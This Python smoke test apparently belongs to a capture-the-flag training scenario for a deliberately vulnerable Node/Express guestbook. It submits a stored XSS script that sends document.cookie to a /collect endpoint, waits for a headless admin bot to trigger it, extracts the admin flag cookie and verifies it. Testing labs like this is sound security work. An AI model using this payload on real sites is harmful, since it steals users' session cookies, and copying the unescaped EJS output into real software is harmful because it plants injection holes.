#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 2（xss-node-express）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查
  2. 首页为纯留言板页面（仅留言板，无题目描述/Hint/Flag 表单/导航提示）
  3. 回调收件箱初始可访问
  4. 未登录 /api/me 返回 401；/verify 错误/缺失 flag 返回 passed=false
  5. 表单提交带存储型 XSS 脚本的留言 → 302 成功
  6. 留言被原样存储并在首页原样输出（EJS <%- %> 漏洞确认）
  7. 管理员审核机器人（真实无头 Chromium）自动登录并访问留言板
  8. 机器人执行脚本，把管理员 Cookie 回传到 /collect?data=...
  9. 回调收件箱 /inbox 中出现管理员 Cookie，且包含环境变量注入的 flag
 10. /verify 接受从管理员 Cookie 中提取的 flag
 11. /healthz 与页面不直接泄露 flag（必须先通过 XSS 获得）

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:3000 \
      --expected-flag "flag{dev_xss_node_express_2026}"
"""

from __future__ import annotations

import argparse
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Any


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


def make_opener(follow_redirects: bool = True) -> urllib.request.OpenerDirector:
    handlers: list[Any] = []
    if not follow_redirects:
        handlers.append(NoRedirect())
    return urllib.request.build_opener(*handlers)


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 15.0,
) -> tuple[int, dict[str, str], str, str]:
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            status = resp.status
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return status, resp_headers, body, resp.geturl()
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body, err.geturl()


def json_post(opener: urllib.request.OpenerDirector, url: str, payload: dict[str, Any]) -> tuple[int, dict[str, str], str, str]:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    return call(opener, "POST", url, data=data, headers={"Content-Type": "application/json; charset=utf-8"})


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="xss-node-express end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:3000", help="靶场实例访问地址")
    parser.add_argument("--expected-flag", default="", help="期望的 flag（调度器注入值）；不填则使用通过 XSS 获得的 flag 做 /verify")
    parser.add_argument("--bot-timeout", type=float, default=90.0, help="等待管理员机器人完成一次访问的超时秒数")
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    c = Checker()
    opener = make_opener(True)
    form_opener = make_opener(False)

    print(f"=== xss-node-express smoke test | base={base} ===")

    # 1. 健康检查
    status, headers, body, _ = call(opener, "GET", f"{base}/healthz")
    health = json.loads(body) if body.startswith("{") else {}
    c.check("healthz returns 200 UP", status == 200 and health.get("status") == "UP", f"HTTP {status} {body.strip()}")

    # 2. 首页与种子留言
    status, _, home, _ = call(opener, "GET", f"{base}/")
    c.check(
        "home page renders a plain guestbook with seeded comment",
        status == 200 and "<title>留言板</title>" in home and "欢迎来到团队留言板" in home and 'action="/comments"' in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    c.check(
        "home page contains no challenge hints, nav shortcuts or flag form",
        all(token not in home for token in ("存储型 XSS", "题目描述", "查看提示", "提交 Flag", "verifyForm", "回调收件箱", "/inbox", "/login", "/collect", "管理员审核")),
        "only guestbook form and comments are rendered",
    )
    c.check("public home page does not contain flag", (not args.expected_flag) or (args.expected_flag not in home), "no flag in HTML")
    c.check("health endpoint does not leak flag", (not args.expected_flag) or (args.expected_flag not in body), "no flag in health JSON")

    # 3. 收件箱与访问控制
    status, _, _, _ = call(opener, "GET", f"{base}/inbox")
    c.check("callback inbox is reachable", status == 200, f"HTTP {status}")
    status, _, body, _ = call(opener, "GET", f"{base}/api/me")
    c.check("unauthenticated /api/me is 401", status == 401, f"HTTP {status} {body.strip()}")
    status, _, body, _ = call(opener, "GET", f"{base}/login")
    c.check("admin login page is reachable", status == 200 and "管理员登录" in body, f"HTTP {status}")

    # 4. /verify 负例
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": "flag{definitely_wrong}"})
    c.check("/verify rejects wrong flag", status == 200 and json.loads(body).get("passed") is False, f"HTTP {status} {body.strip()}")
    status, _, body, _ = json_post(opener, f"{base}/verify", {"not_flag": "x"})
    c.check("/verify treats missing flag as not passed", status == 200 and json.loads(body).get("passed") is False, f"HTTP {status} {body.strip()}")

    # 记录基线（兼容重复运行）
    status, _, body, _ = call(opener, "GET", f"{base}/api/collections")
    baseline = json.loads(body)
    baseline_ids = {item["id"] for item in baseline.get("items", [])}
    status, _, body, _ = call(opener, "GET", f"{base}/api/bot/status")
    bot_before = json.loads(body)
    runs_before = int(bot_before.get("runs", 0))
    print(f"[INFO] baseline: collections={len(baseline_ids)} bot_runs={runs_before} state={bot_before.get('state')}")

    # 5. 通过真实用户表单提交存储型 XSS payload
    payload = "<script>fetch('/collect?data=' + encodeURIComponent(document.cookie))</script>"
    form = urllib.parse.urlencode({"nickname": "attacker", "content": payload}).encode("utf-8")
    status, resp_headers, _, _ = call(
        form_opener, "POST", f"{base}/comments", data=form,
        headers={"Content-Type": "application/x-www-form-urlencoded"},
    )
    location = resp_headers.get("location", "")
    c.check("comment form accepts stored XSS payload (302)", status == 302 and "posted=1" in location, f"HTTP {status} Location={location}")

    # 6. 确认留言被存储并原样输出
    status, _, home, _ = call(opener, "GET", f"{base}/")
    c.check("payload is stored and rendered raw via EJS <%- %>", payload in home, "raw <script>fetch('/collect?...')</script> found in HTML")
    status, _, body, _ = call(opener, "GET", f"{base}/api/comments")
    comments = json.loads(body).get("comments", [])
    c.check("payload persisted in comments store", any(item.get("content") == payload for item in comments), f"comments={len(comments)}")

    # 7. 等待管理员机器人（真实 Chromium）完成访问
    deadline = time.time() + args.bot_timeout
    bot = {}
    while time.time() < deadline:
        status, _, body, _ = call(opener, "GET", f"{base}/api/bot/status")
        bot = json.loads(body)
        if int(bot.get("runs", 0)) > runs_before and bot.get("state") in ("done", "error"):
            break
        time.sleep(1.0)
    c.check(
        "admin bot (headless Chromium) visited the board",
        int(bot.get("runs", 0)) > runs_before and bot.get("state") == "done",
        f"state={bot.get('state')} runs={bot.get('runs')} lastError={bot.get('lastError')}",
    )

    # 8. 等待回调收件箱出现新记录
    new_items: list[dict[str, Any]] = []
    flag_data = ""
    while time.time() < deadline:
        status, _, body, _ = call(opener, "GET", f"{base}/api/collections")
        items = json.loads(body).get("items", [])
        new_items = [item for item in items if item.get("id") not in baseline_ids and "admin_flag=" in item.get("data", "")]
        if new_items:
            flag_data = new_items[0]["data"]
            break
        time.sleep(1.0)
    c.check(
        "XSS exfiltrated admin cookie to /collect",
        bool(new_items) and "admin_flag=" in flag_data,
        f"callback={flag_data[:160]}",
    )

    match = re.search(r"admin_flag=([^;\s]+)", flag_data)
    extracted = urllib.parse.unquote(match.group(1)) if match else ""
    c.check("extracted admin_flag is non-empty", bool(extracted), f"flag={extracted}")
    if args.expected_flag:
        c.check("extracted flag equals expected injected flag", extracted == args.expected_flag, f"expected={args.expected_flag} extracted={extracted}")

    # 9. 回调收件箱页面展示
    status, _, inbox_html, _ = call(opener, "GET", f"{base}/inbox")
    c.check("inbox page displays captured admin cookie", status == 200 and extracted != "" and extracted in inbox_html, f"HTTP {status}")

    # 10. /verify 正例
    status, _, body, _ = json_post(opener, f"{base}/verify", {"flag": extracted})
    c.check("/verify accepts flag extracted via XSS", status == 200 and json.loads(body).get("passed") is True, f"HTTP {status} {body.strip()}")

    # 11. 负向对照：回传数据中的其他 Cookie 不含 flag（sid 为 HttpOnly，脚本读不到）
    c.check("HttpOnly session cookie is not exposed to document.cookie", "sid=" not in flag_data, "only non-HttpOnly admin_flag is readable")

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
